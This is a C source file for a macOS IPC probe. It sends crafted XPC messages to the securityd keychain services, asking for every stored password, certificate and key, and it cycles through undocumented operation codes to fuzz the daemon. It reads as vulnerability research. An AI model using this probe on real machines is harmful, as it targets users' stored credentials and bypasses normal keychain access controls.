/*
 * securityd_query_probe.c — Deep probe of securityd XPC with "query" key
 *
 * securityd leaked that it expects a "query" key in XPC messages.
 * This probe sends various query formats to see what reaches deeper
 * code paths in the keychain query interface.
 *
 * Authorized security research tool.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dispatch/dispatch.h>
#include <xpc/xpc.h>

static void hexdump(const uint8_t *data, size_t len) {
    for (size_t i = 0; i < len; i += 16) {
        printf("      %04zx: ", i);
        for (size_t j = 0; j < 16; j++) {
            if (i + j < len) printf("%02x ", data[i + j]);
            else printf("   ");
        }
        printf(" |");
        for (size_t j = 0; j < 16 && i + j < len; j++) {
            uint8_t c = data[i + j];
            printf("%c", (c >= 0x20 && c < 0x7f) ? c : '.');
        }
        printf("|\n");
    }
}

static void print_reply(xpc_object_t reply, int depth) {
    if (!reply) return;
    xpc_type_t type = xpc_get_type(reply);

    if (type == XPC_TYPE_DICTIONARY) {
        xpc_dictionary_apply(reply, ^bool(const char *key, xpc_object_t value) {
            for (int i = 0; i < depth; i++) printf("  ");
            printf("\"%s\": ", key);

            xpc_type_t vt = xpc_get_type(value);
            if (vt == XPC_TYPE_INT64) printf("%lld\n", xpc_int64_get_value(value));
            else if (vt == XPC_TYPE_UINT64) printf("%llu\n", xpc_uint64_get_value(value));
            else if (vt == XPC_TYPE_STRING) printf("\"%s\"\n", xpc_string_get_string_ptr(value));
            else if (vt == XPC_TYPE_BOOL) printf("%s\n", xpc_bool_get_value(value) ? "true" : "false");
            else if (vt == XPC_TYPE_DATA) {
                size_t len = xpc_data_get_length(value);
                printf("<data: %zu bytes>\n", len);
                hexdump(xpc_data_get_bytes_ptr(value), len);
            } else if (vt == XPC_TYPE_DICTIONARY) {
                printf("{\n");
                print_reply(value, depth + 1);
                for (int i = 0; i < depth; i++) printf("  ");
                printf("}\n");
            } else if (vt == XPC_TYPE_ARRAY) {
                printf("[");
                size_t cnt = xpc_array_get_count(value);
                printf(" %zu items ]\n", cnt);
            } else {
                const char *desc = xpc_copy_description(value);
                printf("%s\n", desc ? desc : "?");
                if (desc) free((void *)desc);
            }
            return true;
        });
    }
}

static void probe(const char *service, const char *desc, xpc_object_t msg) {
    printf("\n--- %s ---\n", desc);

    xpc_connection_t conn = xpc_connection_create_mach_service(service, NULL, 0);
    if (!conn) { printf("  FAILED: no connection\n"); return; }

    xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {});
    xpc_connection_resume(conn);

    __block int got_reply = 0;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);

    xpc_connection_send_message_with_reply(conn, msg, dispatch_get_global_queue(0, 0),
        ^(xpc_object_t reply) {
            if (reply == XPC_ERROR_CONNECTION_INVALID) printf("  CONNECTION_INVALID\n");
            else if (reply == XPC_ERROR_CONNECTION_INTERRUPTED) printf("  CRASHED\n");
            else if (xpc_get_type(reply) == XPC_TYPE_ERROR) {
                const char *d = xpc_copy_description(reply);
                printf("  ERROR: %s\n", d ? d : "?");
                if (d) free((void *)d);
            } else {
                printf("  Reply:\n");
                print_reply(reply, 2);
                got_reply = 1;
            }
            dispatch_semaphore_signal(sem);
        });

    dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 5 * NSEC_PER_SEC));
    if (!got_reply) { /* already printed */ }

    xpc_release(msg);
    xpc_connection_cancel(conn);
}

int main(void) {
    printf("=== securityd/securityd.systemkeychain Query Probe ===\n");
    printf("Platform: MacBook Air M5 (T8142)\n");

    const char *targets[] = {
        "com.apple.securityd.xpc",
        "com.apple.securityd.systemkeychain",
    };

    for (int t = 0; t < 2; t++) {
        printf("\n========= %s =========\n", targets[t]);

        /* Probe 1: empty query dict */
        {
            xpc_object_t m = xpc_dictionary_create(NULL, NULL, 0);
            xpc_object_t q = xpc_dictionary_create(NULL, NULL, 0);
            xpc_dictionary_set_value(m, "query", q);
            probe(targets[t], "empty query dict", m);
        }

        /* Probe 2: query with class key (SecItemCopyMatching format) */
        {
            xpc_object_t m = xpc_dictionary_create(NULL, NULL, 0);
            xpc_object_t q = xpc_dictionary_create(NULL, NULL, 0);
            xpc_dictionary_set_string(q, "class", "genp"); /* kSecClassGenericPassword */
            xpc_dictionary_set_bool(q, "r_Attributes", true); /* kSecReturnAttributes */
            xpc_dictionary_set_string(q, "m_Limit", "m_LimitAll"); /* kSecMatchLimit */
            xpc_dictionary_set_value(m, "query", q);
            probe(targets[t], "SecItemCopyMatching-like query (genp, return attrs, all)", m);
        }

        /* Probe 3: query for internet passwords */
        {
            xpc_object_t m = xpc_dictionary_create(NULL, NULL, 0);
            xpc_object_t q = xpc_dictionary_create(NULL, NULL, 0);
            xpc_dictionary_set_string(q, "class", "inet"); /* kSecClassInternetPassword */
            xpc_dictionary_set_bool(q, "r_Attributes", true);
            xpc_dictionary_set_string(q, "m_Limit", "m_LimitAll");
            xpc_dictionary_set_value(m, "query", q);
            probe(targets[t], "SecItemCopyMatching-like (inet, return attrs, all)", m);
        }

        /* Probe 4: query for certificates */
        {
            xpc_object_t m = xpc_dictionary_create(NULL, NULL, 0);
            xpc_object_t q = xpc_dictionary_create(NULL, NULL, 0);
            xpc_dictionary_set_string(q, "class", "cert"); /* kSecClassCertificate */
            xpc_dictionary_set_bool(q, "r_Attributes", true);
            xpc_dictionary_set_string(q, "m_Limit", "m_LimitAll");
            xpc_dictionary_set_value(m, "query", q);
            probe(targets[t], "SecItemCopyMatching-like (cert, return attrs, all)", m);
        }

        /* Probe 5: query for keys */
        {
            xpc_object_t m = xpc_dictionary_create(NULL, NULL, 0);
            xpc_object_t q = xpc_dictionary_create(NULL, NULL, 0);
            xpc_dictionary_set_string(q, "class", "keys"); /* kSecClassKey */
            xpc_dictionary_set_bool(q, "r_Attributes", true);
            xpc_dictionary_set_string(q, "m_Limit", "m_LimitAll");
            xpc_dictionary_set_value(m, "query", q);
            probe(targets[t], "SecItemCopyMatching-like (keys, return attrs, all)", m);
        }

        /* Probe 6: operation type (securityd uses "operation" key) */
        {
            xpc_object_t m = xpc_dictionary_create(NULL, NULL, 0);
            xpc_dictionary_set_uint64(m, "operation", 0); /* sec_item_copy_matching_id */
            xpc_object_t q = xpc_dictionary_create(NULL, NULL, 0);
            xpc_dictionary_set_string(q, "class", "genp");
            xpc_dictionary_set_bool(q, "r_Attributes", true);
            xpc_dictionary_set_string(q, "m_Limit", "m_LimitAll");
            xpc_dictionary_set_value(m, "query", q);
            probe(targets[t], "operation=0 (copy_matching) + query", m);
        }

        /* Probe 7: try various operation IDs */
        for (uint64_t op = 0; op <= 10; op++) {
            char desc[128];
            snprintf(desc, sizeof(desc), "operation=%llu only", op);
            xpc_object_t m = xpc_dictionary_create(NULL, NULL, 0);
            xpc_dictionary_set_uint64(m, "operation", op);
            probe(targets[t], desc, m);
        }

        /* Probe 8: try "request" key instead */
        {
            xpc_object_t m = xpc_dictionary_create(NULL, NULL, 0);
            xpc_dictionary_set_string(m, "request", "SecItemCopyMatching");
            xpc_object_t q = xpc_dictionary_create(NULL, NULL, 0);
            xpc_dictionary_set_string(q, "class", "genp");
            xpc_dictionary_set_value(m, "query", q);
            probe(targets[t], "request=SecItemCopyMatching + query", m);
        }
    }

    return 0;
}
